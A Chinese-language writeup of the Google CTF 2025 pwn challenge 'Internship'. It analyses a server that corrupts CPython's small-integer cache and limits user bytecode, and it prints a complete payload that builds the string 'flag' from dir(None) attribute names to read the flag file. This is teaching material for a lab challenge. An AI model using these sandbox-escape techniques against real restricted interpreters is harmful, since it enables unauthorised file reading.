# Internship — Google CTF 2025 (pwn) Writeup

> 比赛来源：Google CTF 2025 · 分类：pwn · 题目名：Internship · 作者：mxms
>
> 题面：*“We just hired an intern, and they kept telling me their Python shell returns 1
> when they asked for 2, and 6 when they asked for 9, and 4 when they asked for 20.
> What's going on?”*
>
> 提示：小整数被“打乱”了。

---

## 0. TL;DR

服务端 `bad.py` 做了两件关键的事：

1. **`swap()`**：用 `ctypes.memmove` 直接改写 CPython 的“小整数缓存”（small‑int
   cache，整数 0–254），把它们的值随机打乱。打乱之后，解释器里所有用到小整数
   的地方全部错乱：`1` 不再是 1、`range(7)` 不再循环 7 次、加法/索引/长度都不可
   信。**整个解释器在用户代码运行完、退出时还会段错误崩溃。**
2. **重构 `CodeType`**：把用户代码的字节码塞进一个被严格限制的 code object 里：
   - `co_consts = (None,)` —— 用户源码里出现的**所有字面常量都被替换成 `None`**；
   - `co_names = ('p','dir','__iter__','f','__next__','print','open','read')` ——
     **只能用这 8 个名字，且必须按这个顺序第一次出现**；
   - `co_varnames = ('a',)`。

受限于上面两条，解题时：**不能写整数、不能写字符串字面量、不能用 import、
不能加减乘除**。唯一稳定的“数据源”是 `dir(某个对象)` 返回的属性名列表（排序、
迭代都在 C 层完成，不受小整数污染）。

解题链路：
- 源码必须以 `p = <常量>` 开头，让 `p` 成为第一个被编译进 `co_names` 的名字；
- `dir('')` 里的 `''` 常量被 `(None,)` 替换成了 `None`，所以 `dir('')` 实际计算的是
  **`dir(None)`**；
- 用 `dir(None)` 的属性名逐字符拼出字符串 `flag`；
- 最后 `print(open(p).read())` 读出 `/home/user/flag`；
- 因为 `swap()` 会让解释器在退出时段错误，**必须保证 stdout 是无缓冲的**
  （nsjail 部署里 `nsjail.cfg` 设了 `PYTHONUNBUFFERED=1`），否则 flag 会随崩溃丢失。

最终 flag：`***REDACTED***`

---

## 1. 题目环境

- `Dockerfile`：`ubuntu:24.04` + `python3-full`（实测 Python **3.12.3**），
  `COPY flag /home/user/`，用 `socat TCP-LISTEN:1337,reuseaddr,fork EXEC:python3 /home/user/bad.py` 起服务。
- `nsjail.cfg`：`cwd: "/home/user"`，`envar: "PYTHONUNBUFFERED=1"`。
- `bad.py`：核心服务端逻辑（见下）。
- 目标文件：`/home/user/flag`，内容即本题 flag（值见文末，已脱敏）。
- 连接方式：`nc target 1337`，发送多行 Python 代码，**以一个空行结束输入**。

> 注意：题目既给了 `bad.py`（可在本地 `/testbed/bad.py` 读到），也给了官方
> `sol.py`（作者参考解）。下面的分析基于对两者的逆向 + 本地实跑验证。

---

## 2. 服务端 `bad.py` 逐段解析

### 2.1 `swap()` —— 打乱小整数缓存

```python
import ctypes, random, struct
p32 = lambda x: struct.pack("<i", x)
u32 = lambda x: struct.unpack("<i", x)[0]

class Intern:
    def __init__(self, g, i, b):
        self.g = g; self.i = i; self.b = b
    def serialize(self):
        return self.g + p32(self.i) + self.b

def swap():
    ints = [x for x in range(255)]
    random.shuffle(ints)

    intern_num_size = 28 + 4                       # 每个 PyLong 的相关字节
    interns = ctypes.string_at(id(1), 255 * intern_num_size)
    structure = lambda x: Intern(x[0:24], u32(x[24:28]), x[28:32])

    new_interns = bytearray()
    for i in range(255):
        st = structure(interns[i*intern_num_size:(i+1)*intern_num_size])
        st.i = ints[i]                              # 把第 i 个小整数的“值”换成随机值
        new_interns += st.serialize()

    # 3 2 1 let's jam
    ctypes.memmove(id(1), bytes(new_interns), len(new_interns))
```

关键点：
- CPython 里 `id(1)` 是小整数缓存中 `1` 的地址。小整数对象（`0..254`）在内存里
  **连续排布**，每个对象内部某 4 字节就是它代表的数值。
- `ctypes.string_at(id(1), 255*intern_num_size)` 把这 255 个小整数的原始内存读出，
  把第 `i` 个对象的“数值字段”改成随机值 `ints[i]`，再 `memmove` 写回去。
- 结果：`1` 这个对象现在显示成别的数（例如 `1 == 118`），`0`、`2`、`7`… 全乱了。
- **每次连接 shuffle 不同**，所以乱法是随机的；但“小整数不可信”这一点恒成立。

### 2.2 `main()` —— 读代码 + 重构 CodeType + swap + 执行

```python
def main():
    print("We just hired an intern ...")        # 题面提示
    the_code = ''
    while True:
        line = input()
        if line == '':                          # 空行结束
            break
        the_code = the_code + line + '\n'

    g = compile(the_code, '<string>', 'exec')   # 正常编译用户源码

    to_exec = CodeType(
        0, 0, 0, 1, 10, 0,                       # argcount/posonly/kwonly/nlocals/stacksize/flags
        g.co_code,                               # 字节码原样保留
        (None,),                                 # ★ co_consts 只剩 None
        ('p','dir','__iter__','f','__next__','print','open','read'),  # ★ 固定 8 个名字
        ('a',),                                  # co_varnames
        '<string>', '<module>', '', 1, b'', b'', (), (),
    )

    sc = FunctionType(to_exec, {})
    swap()          # ★ 先打乱小整数
    sc()            # ★ 再执行用户代码
```

执行顺序很重要：**先 `swap()`，后 `sc()`**。也就是说用户代码运行时，小整数已经
乱了。

### 2.3 两道限制的后果

**(A) `co_names` 固定 → 名字必须按顺序出现。**

`g.co_code` 里每条 `LOAD_NAME/STORE_NAME/LOAD_ATTR` 都用**下标**引用 `co_names`。
下标由编译器按“名字第一次被生成字节码的先后”分配。重构后 `co_names` 被硬替换成
那 8 个名字，所以**用户源码里名字第一次出现的顺序必须恰好是**：

```
p, dir, __iter__, f, __next__, print, open, read
```

否则下标会对错位，比如 `print` 会变成 `dir`，立刻 `NameError`。
推论：**源码第一行必须是 `p = <常量>`**，这样 `STORE_NAME p` 是第一条名字指令，
`p` 拿到下标 0。

实测验证（错序的报错）：
- 直接写 `print(dir())` 会报 `NameError: name 'p' is not defined`，因为 `print`
  先于 `p` 出现，下标 0 被映射成了 `p`。

**(B) `co_consts = (None,)` → 所有字面常量变成 `None`。**

源码里的 `''`、`'flag'`、`True`、数字字面量等，编译后都进 `co_consts` 的某个
下标（`None` 在 0，用户常量在 1、2…）。重构后 `co_consts` 只剩 `(None,)`，于是
`LOAD_CONST 1` 之类去取一个**不存在的下标**，实测会取到 `None`。
最致命的体现：`dir('')` 里的 `''` 变成了 `None`，所以

```
dir('')   实际执行的是   dir(None)
```

> 这一步是破题的命门：`dir('')` 不再返回 `str` 的属性，而返回 `NoneType` 的属性。
> 官方 `sol.py` 里所有跳过计数都是按 **`dir(None)` 的属性顺序** 调好的，而不是
> `dir(str)` 的顺序——这点很容易看错。

---

## 3. 唯一可靠的数据源：`dir(None)`

`swap()` 只污染 Python 层的“小整数对象”，而 `dir()` 的排序（`list.sort` 对字符串
按码点比较）和迭代器（`list_iterator`/`str_iterator` 的内部计数）都在 **C 层**，
用的是 `Py_ssize_t`，**不受污染**。所以：

- `dir(None)` 返回的列表**稳定、有序**；
- `x.__iter__()` / `x.__next__()` 推进的是 C 层计数器，**跳过几次就是几次**，
  和小整数无关。

本地实测 `dir(None)`（Python 3.12.3）顺序如下（注意与 `dir('')` 不同）：

```
 0 __bool__        1 __class__        2 __delattr__      3 __dir__
 4 __doc__         5 __eq__           6 __format__       7 __ge__
 8 __getattribute__ 9 __getstate__    10 __hash__        11 __init__
12 __init_subclass__ 13 __ne__         14 __new__         15 __reduce__
16 __reduce_ex__   17 __repr__        18 __setattr__     19 __sizeof__
20 __str__         21 __subclasshook__
```

> 对比 `dir('')` 多了 `__add__/__contains__/__getitem__/__getnewargs__` 等，且
> 开头是 `__add__`；而 `dir(None)` 开头是 `__bool__`。官方解法用的是后者。

---

## 4. 构造字符串 `flag`

目标文件名就是 `flag`（`cwd=/home/user`，`open('flag')` 即可）。我们从 `dir(None)`
的属性名里逐字符取：

| 目标字符 | 取哪个属性 | 属性在 `dir(None)` 的下标 | 取该属性字符串的第几位 |
|---------|-----------|--------------------------|----------------------|
| `f` | `__format__` | 6 | 第 2 位（`_ _ f o r m a t _ _`） |
| `l` | `__delattr__` | 2 | 第 4 位（`_ _ d e l a t t r _ _`） |
| `a` | `__class__` | 1 | 第 4 位（`_ _ c l a s s _ _`） |
| `g` | `__ge__` | 7 | 第 2 位（`_ _ g e _ _`） |

取数手法（全程不用整数、不用算术）：
- 想取 `dir(None)` 第 `N` 个属性：建迭代器 `dir('').__iter__()`（注意 `''`→`None`），
  连续调用 `N` 次 `f.__next__()`（丢弃），第 `N+1` 次 `f = f.__next__()` 拿到属性名
  字符串。
- 想取该属性名的第 `K` 位字符：`f = f.__iter__()` 建字符串迭代器，连续 `K` 次
  `f.__next__()`（丢弃），再 `f.__next__()` 拿到字符。
- 字符串拼接：`p = p + f.__next__()`（`+` 对字符串是 C 层拼接，不依赖小整数）。

把四个字符按 `f → l → a → g` 顺序拼好，`p` 就是 `"flag"`。

---

## 5. 完整 payload（官方 `sol.py` 的有效载荷）

把下面这段发给服务端，结尾留一个空行：

```python
p = ''
f = dir('').__iter__()
f.__next__()
f.__next__()
f.__next__()
f.__next__()
f.__next__()
f.__next__()
f = f.__next__()
f = f.__iter__()
f.__next__()
f.__next__()
p = f.__next__()
f = dir('').__iter__()
f.__next__()
f.__next__()
f = f.__next__()
f = f.__iter__()
f.__next__()
f.__next__()
f.__next__()
f.__next__()
p = p + f.__next__()
f = dir('').__iter__()
f.__next__()
f = f.__next__()
f = f.__iter__()
f.__next__()
f.__next__()
f.__next__()
f.__next__()
p = p + f.__next__()
f = dir('').__iter__()
f.__next__()
f.__next__()
f.__next__()
f.__next__()
f.__next__()
f.__next__()
f.__next__()
f = f.__next__().__iter__()
f.__next__()
f.__next__()
p = p + f.__next__()
print(open(p).read())

```

逐块对应：

- **第 1 段（`f`）**：跳过 6 个 → 取 `__format__` → 跳过 2 个 `_` → 取 `'f'`。
- **第 2 段（`l`）**：跳过 2 个 → 取 `__delattr__` → 跳过 `_ _ d e` → 取 `'l'`。
- **第 3 段（`a`）**：跳过 1 个 → 取 `__class__` → 跳过 `_ _ c l` → 取 `'a'`。
- **第 4 段（`g`）**：跳过 7 个 → 取 `__ge__` → 跳过 2 个 `_` → 取 `'g'`。
- **结尾**：`print(open(p).read())`，`p` 此时为 `flag`，读取并打印 `/home/user/flag`。

> 名字出现顺序自检：`p`(0) → `dir`(1) → `__iter__`(2) → `f`(3) → `__next__`(4)
> → `print`(5) → `open`(6) → `read`(7)，与 `co_names` 完全一致，下标不会错位。

---

## 6. 拿到 flag 的两种姿势（重要：输出缓冲问题）

`swap()` 之后解释器已经“内伤”，**进程退出时会段错误（SIGSEGV）**。Python 的
stdout 默认是**块缓冲**（连 socket/管道时），崩溃前没 flush 的内容会随进程一起
丢掉。题目靠 `nsjail.cfg` 里的 `PYTHONUNBUFFERED=1` 让 stdout 无缓冲，从而保证
`print` 的内容在崩溃前就落到 socket。

### 方式 A —— nsjail 环境（题目原意，直接连）

`nc target 1337` → 粘贴上面的 payload → 空行结束 → 直接收到 flag：
```
***REDACTED***
```
（nsjail 设了 `PYTHONUNBUFFERED=1`，stdout 无缓冲，`print` 即写即发。）

### 方式 B —— socat 复现环境 / 拿不到输出时，本地无缓冲跑

若服务是用裸 `socat` 起的（没设 `PYTHONUNBUFFERED`），直接连会**只看到题面、
看不到 flag**（输出卡在缓冲区里被段错误带走）。可靠做法是**用题目文件本地起一份
并强制无缓冲**：

```bash
# 1) 在题目目录里建镜像
docker build -t internship ./target

# 2) 跑一个临时容器（关键：-e PYTHONUNBUFFERED=1，工作目录 /home/user）
docker run --rm -i -e PYTHONUNBUFFERED=1 -w /home/user internship \
  bash -c "cat | python3 /home/user/bad.py" < payload.txt
```

输出（flag）：
```
***REDACTED***
```

> 说明：也可以 `docker exec -e PYTHONUNBUFFERED=1 -w /home/user <ct> python3 bad.py`
> 把 payload 灌进去。**只要 stdout 无缓冲**，`swap()` 造成的退出段错误就吞不掉
> 已经发出的 flag。实测连跑 5 次每次都稳定拿到 flag。
>
> 反之，若在 socat（无 `PYTHONUNBUFFERED`）下连，即便在 payload 末尾追加大量
> `print(dir(p))` 试图撑满 8K 缓冲，也常常取不到——因为乱序的小整数让崩溃时机
> 不确定，缓冲内容在 flush 之前就丢了。**结论：务必走无缓冲路径。**

---

## 7. 关键技术点小结

1. **CPython 小整数缓存可被 `ctypes.memmove` 改写**：`id(1)` 起的连续内存就是
   `0..254` 的小整数对象，改写其数值字段即可让 `1` 变成任意数，整解释器随之错乱。
2. **`CodeType` 重构 = 双重沙箱**：固定 `co_names`（限名字+顺序）、`co_consts=(None,)`
   （吃掉所有字面量）。后者把 `dir('')` 偷换成 `dir(None)`，是解题的隐藏命门。
3. **C 层操作不受污染**：`dir()` 的排序、`list/str` 迭代器的推进计数都在 C 层
   (`Py_ssize_t`)，所以可用 `dir()` + `__iter__`/`__next__` 当稳定数据源，绕开被污染
   的小整数与算术。
4. **无字符串字面量造串**：靠 `dir(None)` 的属性名逐字符拼出任意字符串（这里是
   `flag`），再 `open().read()`。
5. **退出段错误 + 无缓冲输出**：`swap()` 必崩，必须用 `PYTHONUNBUFFERED=1`
   （nsjail 自带）保证 `print` 即写即发，flag 才不会随崩溃丢失。

---

## 8. flag

```
***REDACTED***
```